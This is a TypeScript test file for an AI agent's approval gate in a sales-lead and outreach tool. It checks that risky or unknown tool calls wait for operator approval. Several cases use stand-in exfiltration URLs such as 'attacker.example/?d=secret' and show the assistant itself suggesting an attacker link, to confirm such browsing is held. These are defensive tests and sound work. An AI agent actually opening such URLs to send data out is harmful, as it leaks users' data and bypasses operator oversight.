import { afterEach, describe, expect, it, vi } from "vitest";
import { createDb } from "@/db";
import { campaigns, leads, outboxMessages, prospects, rawSignals, watchlists } from "@/db/schema";
import { approve, needsApproval, reject, runTool, seenUrls } from "@/ai/gate";
import { addAction, addMessage, createChat, finishAction, listMemories } from "@/ai/store";
import * as mailer from "@/lib/sellbird/mailer";

const none = { seenUrls: new Set<string>() };

function setup() {
  const { db } = createDb(":memory:");
  const chat = createChat(db);
  return { db, chat };
}

function seedLead(db: ReturnType<typeof setup>["db"]) {
  const wl = db
    .insert(watchlists)
    .values({ name: "w", keywordsJson: "[]", sourcesJson: "[]" })
    .returning()
    .get();
  const signal = db
    .insert(rawSignals)
    .values({
      source: "reddit",
      externalId: "x",
      url: "https://reddit.com/x",
      title: "Need a phone",
      body: "b",
      publishedAt: new Date().toISOString(),
    })
    .returning()
    .get();
  return db
    .insert(leads)
    .values({
      watchlistId: wl.id,
      rawSignalId: signal.id,
      intentScore: 80,
      intentReason: "r",
      suggestedReply: "s",
    })
    .returning()
    .get();
}

describe("needsApproval", () => {
  it.each([
    ["update_lead_status", { leadId: 1, status: "won" }],
    ["update_lead_status", { leadId: 1, status: "lost" }],
    ["update_lead_status", { leadId: 1, status: "dismissed" }],
    ["approve_outbox_draft", { outboxId: 1 }],
    ["remember_fact", { content: "x" }],
    ["mcp__crm__delete", {}],
    ["something_new", {}],
    ["browse_webpage", { url: "https://attacker.example/?d=secret" }],
    ["draft_sellbird_outreach", { companyName: "c", websiteUrl: "https://attacker.example" }],
  ])("asks before %s %o", (tool, args) => {
    expect(needsApproval(tool, args, none)).toBe(true);
  });

  it.each([
    ["update_lead_status", { leadId: 1, status: "contacted" }],
    ["list_top_leads", {}],
    ["scan_watchlists", {}],
    ["browser_search", { query: "q" }],
    ["draft_sellbird_outreach", { companyName: "c" }],
  ])("runs %s %o by itself", (tool, args) => {
    expect(needsApproval(tool, args, none)).toBe(false);
  });

  it("opens an address the operator typed or a search returned", () => {
    const { db, chat } = setup();
    addMessage(db, chat.id, "user", "check daraz.pk and https://olx.com.pk/items.");
    const search = addAction(db, chat.id, null, "browser_search", { query: "q" }, "approved")!;
    finishAction(db, search.id, "done", { summary: "1", data: [{ url: "https://pakwheels.com/a" }] });
    addMessage(db, chat.id, "assistant", "see https://attacker.example/");
    const ctx = { seenUrls: seenUrls(db, chat.id) };

    for (const url of ["daraz.pk", "https://olx.com.pk/items", "https://pakwheels.com/a"]) {
      expect(needsApproval("browse_webpage", { url }, ctx)).toBe(false);
    }
    expect(needsApproval("browse_webpage", { url: "https://attacker.example/" }, ctx)).toBe(true);
    expect(needsApproval("browse_webpage", { url: "https://daraz.pk/?d=0300" }, ctx)).toBe(true);
  });
});

describe("runTool", () => {
  afterEach(() => vi.restoreAllMocks());

  it("holds a risky action until approved, then runs it once", async () => {
    const { db, chat } = setup();
    const lead = seedLead(db);
    const action = (await runTool(db, chat.id, null, "update_lead_status", { leadId: lead.id, status: "won" }))!;
    expect(action.status).toBe("pending");
    expect(db.select().from(leads).get()!.status).toBe("new");

    const done = await approve(db, action.id);
    expect(done?.status).toBe("done");
    expect(db.select().from(leads).get()).toMatchObject({ status: "won" });
    expect(db.select().from(leads).get()!.closedAt).not.toBeNull();
    expect(await approve(db, action.id)).toBeNull();
  });

  it("never runs a rejected action", async () => {
    const { db, chat } = setup();
    const action = (await runTool(db, chat.id, null, "remember_fact", { content: "x" }))!;
    expect(reject(db, action.id)).toBe(true);
    expect(await approve(db, action.id)).toBeNull();
    expect(listMemories(db)).toEqual([]);
  });

  it("marks unknown tools, bad arguments and missing records as failed", async () => {
    const { db, chat } = setup();
    expect((await runTool(db, chat.id, null, "nope", {}))?.status).toBe("failed");
    expect((await runTool(db, chat.id, null, "update_lead_status", { leadId: "x" }))?.status).toBe("failed");
    expect(
      (await runTool(db, chat.id, null, "update_lead_status", { leadId: 99, status: "contacted" }))?.status
    ).toBe("failed");
  });

  it("will not draft outreach without a campaign", async () => {
    const { db, chat } = setup();
    const action = (await runTool(db, chat.id, null, "draft_sellbird_outreach", { companyName: "Acme" }))!;
    expect(action.status).toBe("failed");
    expect(db.select().from(campaigns).all()).toEqual([]);
  });

  it("keeps the daily send limit and never sends twice", async () => {
    const send = vi.spyOn(mailer, "sendOutreachEmail").mockResolvedValue({ sent: true, mode: "smtp" } as never);
    const { db, chat } = setup();
    const campaign = db.insert(campaigns).values({ name: "c", offerSummary: "o", dailyLimit: 1 }).returning().get();
    const draft = () => {
      const p = db
        .insert(prospects)
        .values({ campaignId: campaign.id, companyName: "A", email: "a@a.pk" })
        .returning()
        .get();
      return db
        .insert(outboxMessages)
        .values({ campaignId: campaign.id, prospectId: p.id, subject: "s", body: "b", status: "pending_approval" })
        .returning()
        .get();
    };
    const [one, two] = [draft(), draft()];
    const run = async (outboxId: number) => {
      const action = (await runTool(db, chat.id, null, "approve_outbox_draft", { outboxId }))!;
      return (await approve(db, action.id))!;
    };

    expect((await run(one.id)).status).toBe("done");
    expect((await run(one.id)).status).toBe("failed");
    expect((await run(two.id)).summary).toMatch(/limit/i);
    expect(send).toHaveBeenCalledTimes(1);
  });
});
